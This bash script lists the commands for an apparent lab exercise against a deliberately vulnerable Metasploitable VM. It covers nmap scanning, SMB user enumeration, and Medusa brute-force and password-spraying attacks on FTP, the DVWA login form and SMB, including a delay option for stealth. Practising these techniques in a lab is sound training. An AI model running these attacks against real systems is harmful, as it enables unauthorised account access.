#!/bin/bash

################################################################################
# BASIC ATTACK - COMMANDS USED
# Description: Script with all commands executed during the challenge
################################################################################

echo "=========================================="
echo "ENVIRONMENT CONFIGURATION"
echo "=========================================="

# Check Medusa installation
medusa -h

# Check connectivity between VMs
ping -c 4 <IP_METASPLOITABLE>

# Discover active services on the target
nmap -sV <IP_METASPLOITABLE>

# More detailed scan (optional)
nmap -sC -sV -p- <IP_METASPLOITABLE>


echo ""
echo "=========================================="
echo "SCENARIO 1: BRUTE FORCE ATTACK ON FTP"
echo "=========================================="

# Check if FTP service is active
nmap -p 21 <IP_METASPLOITABLE>

# Basic brute force attack on FTP
medusa -h <IP_METASPLOITABLE> -u msfadmin -P wordlists/passwords.txt -M ftp

# Attack with user and password lists
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp

# Verbose attack (to see attempts in real time)
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -v 6

# Attack with parallel threads (faster)
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4

# Validate discovered credentials
ftp <IP_METASPLOITABLE>
# User: [found_user]
# Password: [found_password]


echo ""
echo "=========================================="
echo "SCENARIO 2: ATTACK ON WEB FORM (DVWA)"
echo "=========================================="

# Access DVWA
firefox http://<IP_METASPLOITABLE>/dvwa &

# Identify login form structure
# URL: http://<IP_METASPLOITABLE>/dvwa/login.php
# Method: POST
# Fields: username, password
# Error message: "Login failed"

# Brute force attack on web form
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"

# Variation with specific user
medusa -h <IP_METASPLOITABLE> -u admin -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Login failed"

# Validate discovered credentials via browser
# Access: http://<IP_METASPLOITABLE>/dvwa/login.php


echo ""
echo "=========================================="
echo "SCENARIO 3: PASSWORD SPRAYING ON SMB"
echo "=========================================="

# Enumerate system users (method 1)
enum4linux -U <IP_METASPLOITABLE>

# Enumerate system users (method 2)
nmap -p 139,445 --script smb-enum-users <IP_METASPLOITABLE>

# Check SMB shares
smbclient -L //<IP_METASPLOITABLE> -N

# Password Spraying: use common password on multiple users
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -p password -M smbnt

# Complete brute force attack on SMB
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt

# Attack with delay to avoid blocking (more stealth)
medusa -h <IP_METASPLOITABLE> -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -T 2

# Validate SMB access with discovered credentials
smbclient //<IP_METASPLOITABLE>/tmp -U [found_user]


echo ""
echo "=========================================="
echo "USEFUL ADDITIONAL COMMANDS"
echo "=========================================="

# List all available modules in Medusa
medusa -d

# View help for a specific module (example: FTP)
medusa -M ftp -q

# Capture traffic during the attack (for later analysis)
tcpdump -i eth0 -w captura_ataque.pcap host <IP_METASPLOITABLE>

# Analyze capture with Wireshark
wireshark captura_ataque.pcap &

# Generate report of found vulnerabilities
echo "Discovered credentials:" > relatorio.txt
echo "FTP - user:password" >> relatorio.txt
echo "DVWA - user:password" >> relatorio.txt
echo "SMB - user:password" >> relatorio.txt


echo ""
echo "=========================================="
echo "IMPORTANT NOTES"
echo "=========================================="
echo "1. Replace <IP_METASPLOITABLE> with the real IP of your VM"
echo "2. Adjust the wordlist paths according to your structure"
echo "3. Use -v 6 for verbose mode (see all attempts)"
echo "4. Use -t [number] to adjust parallel threads"
echo "5. Use -T [seconds] to add delay between attempts"
echo "=========================================="